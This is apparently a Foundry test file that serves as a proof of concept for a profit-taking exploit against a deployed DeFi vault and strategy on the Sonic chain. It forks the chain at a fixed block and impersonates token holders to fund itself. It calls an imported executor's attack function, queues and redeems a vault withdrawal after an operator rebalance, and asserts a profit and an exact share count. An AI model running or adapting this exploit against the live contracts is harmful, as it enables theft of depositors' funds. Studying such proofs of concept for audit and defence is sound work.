// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;
import "../src/Ex28Executor.sol";
interface Vm { function createSelectFork(string calldata, uint256) external returns (uint256); function prank(address) external; function warp(uint256) external; }
interface IERC20 { function balanceOf(address) external view returns (uint256); function approve(address,uint256) external returns (bool); function transfer(address,uint256) external returns (bool); }
interface ILBPair { function getActiveId() external view returns (uint24); }
interface IVault is IERC20 { function getCurrentRound() external view returns (uint256); function queueWithdrawal(uint256,address) external returns (uint256); function redeemQueuedWithdrawal(uint256,address) external returns (uint256,uint256); }
interface IStrategy { function rebalance(uint24,uint24,uint24,uint24,uint256,uint256,bytes calldata) external; }
interface ILens { function getTokenPriceNative(address) external view returns (uint256); }
contract Ex28RefactorTest {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    address constant VAULT = 0xfE072C9cAA8C01FFD21eC4534E6d07F42c6c036B;
    address constant STRAT = 0xA4bbA2e13b694b4001F9c27Fed821cad93B78194;
    address constant WBTC  = 0x0555E30da8f98308EdB960aa94C0Db47230d2B9c;
    address constant USSD  = 0x000000000eCcFf26B795F73fb0A70d48da657fEf;
    address constant WS    = 0x039e2fB66102314Ce7b64Ce5Ce3E5183bc94aD38;
    address constant LENS  = 0x189F3FAEE49F744b76dC0B2549a20146E836aa37;
    address constant OP    = 0x0F25e8280fB6a342c6bc54AF56d25c6e4ca0dAc0;
    event log_named_uint(string key, uint256 val);
    function setUp() public { vm.createSelectFork("https://sonic-rpc.publicnode.com", 84435990); }
    function test_refactored_helper() public {
        Ex28Executor ex = new Ex28Executor();
        vm.prank(0x1fD4D6a6525ab9d43B399A144A7431698DA12B0b); IERC20(WBTC).transfer(address(this), 10_000);
        vm.prank(0x26c5899d8Cf2c948e828caEeB7EC299935997B92); IERC20(USSD).transfer(address(this), 18_217e18);
        vm.prank(0xeaD4f665D24055bBAE840ac652fFa15702927494); IERC20(USSD).transfer(address(this), 1_783e18);
        IERC20(WBTC).approve(address(ex), type(uint256).max);
        IERC20(USSD).approve(address(ex), type(uint256).max);
        ILens lens = ILens(LENS);
        uint256 p0 = lens.getTokenPriceNative(WBTC); uint256 u0 = lens.getTokenPriceNative(USSD);
        uint256 fair = p0 * 1e18 / u0; uint256 startVal = 10_000 * fair / 1e8 + 20_000e18;
        uint256 shares = ex.attack(20_000e18, 9_000, 1);
        uint256 round = IVault(VAULT).queueWithdrawal(shares, address(this));
        vm.warp(block.timestamp + 1 days);
        vm.prank(OP); IStrategy(STRAT).rebalance(0,0,0,0,0,0,"");
        (uint256 ox, uint256 oy) = IVault(VAULT).redeemQueuedWithdrawal(round, address(this));
        uint256 endVal = IERC20(WBTC).balanceOf(address(this)) * fair / 1e8 + IERC20(USSD).balanceOf(address(this)) + IERC20(WS).balanceOf(address(this)) * u0 / 1e18;
        emit log_named_uint("shares", shares);
        emit log_named_uint("outX", ox);
        emit log_named_uint("outY", oy);
        emit log_named_uint("profit", endVal - startVal);
        require(endVal > startVal, "no profit");
        require(shares == 32738781894077372262378117440, "shares mismatch");
    }
}
